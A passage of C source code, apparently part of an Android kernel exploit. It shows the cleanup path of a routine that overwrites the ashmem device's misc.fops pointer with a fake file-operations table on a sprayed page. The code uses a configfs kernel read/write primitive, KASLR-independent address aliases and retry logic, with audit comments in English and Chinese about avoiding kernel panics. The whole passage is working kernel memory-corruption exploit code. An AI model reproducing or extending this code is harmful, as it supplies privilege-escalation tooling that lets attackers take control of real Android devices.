    pr_warning("cfi fail: boot_id repair did not confirm (non-fatal); "
               "device may need a reboot for apps to launch cleanly\n");
    fsync(STDERR_FILENO);
  }

  if (dirty) {
    /* AUDIT R42 (C3): 删除 !kaslr_done 时用未加 slide 的 canon_addr 备用恢复，
     * 统一只用 KASLR 无关的 p0_data_alias(ASHMEM_FOPS) 有限重试 3 次。 */
    uint64_t original_fops_fail = p0_data_alias(ASHMEM_FOPS);
    int restored_ok = 0;
    ssize_t rw = -1, rr = -1;
    uint64_t after_fail = 0;
    for (int rtry = 0; rtry < 3; rtry++) {
      rw = configfs_write_once(wfd, misc_fops, &original_fops_fail,
                               sizeof(original_fops_fail));
      after_fail = 0;
      rr = configfs_read_once(wfd, misc_fops, &after_fail, sizeof(after_fail));
      if (rr == (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
      }
      if (rr == (ssize_t)sizeof(after_fail) &&
          (after_fail & FOPS_PTR_MASK) ==
              (original_fops_fail & FOPS_PTR_MASK)) {
        restored_ok = 1;
        break;
      }
      usleep(10000);
    }
    /*
     * AUDIT C-4/C-5 (2026-12-05): verify the restore actually landed. A
     * silently failed restore leaves the kernel pointing *misc.fops at our
     * page; once the process exits that page is recycled and every later
     * open("/dev/ashmem") walks a dangling table → PANIC_ON_OOPS.
     */
    if (restored_ok) {
      /* AUDIT R42 (C2): fail 主恢复已验证成功，清 dirty / maybe_fake。 */
      misc_fops_maybe_fake = 0;
      dirty = 0;
      pr_success("cfi fail: restored misc.fops via p0 alias %016llx\n",
                 (unsigned long long)original_fops_fail);
      fsync(STDERR_FILENO);
    } else {
      cfi_dirty_seen = 1;
      fops_after = after_fail;
      pr_warning("cfi fail: MISC.FOPS RESTORE FAILED after 3 tries "
                 "(w=%zd r=%zd want=%016llx got=%016llx)\n",
                 rw, rr, (unsigned long long)original_fops_fail,
                 (unsigned long long)after_fail);
      fsync(STDERR_FILENO);
      arm_kernel_dirty_guard();
      park_forever("*ashmem_misc.fops could not be restored to p0 real fops "
                   "after 3 retries; the kernel still points at the sprayed "
                   "page.");
    }
    uint64_t null_owner_fail = 0;
    if (!dirty) {
      configfs_write_once(
          wfd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
    }
  }
  /* AUDIT R42 (B): 不关闭仍由 g_fake_fops_fd 引用的 fd。 */
  if (fd != g_fake_fops_fd) {
    if (close(fd) != 0) {
      pr_info("try_cfi fail close errno=%d (non-fatal)\n", errno);
    }
  }
  return 0;
}
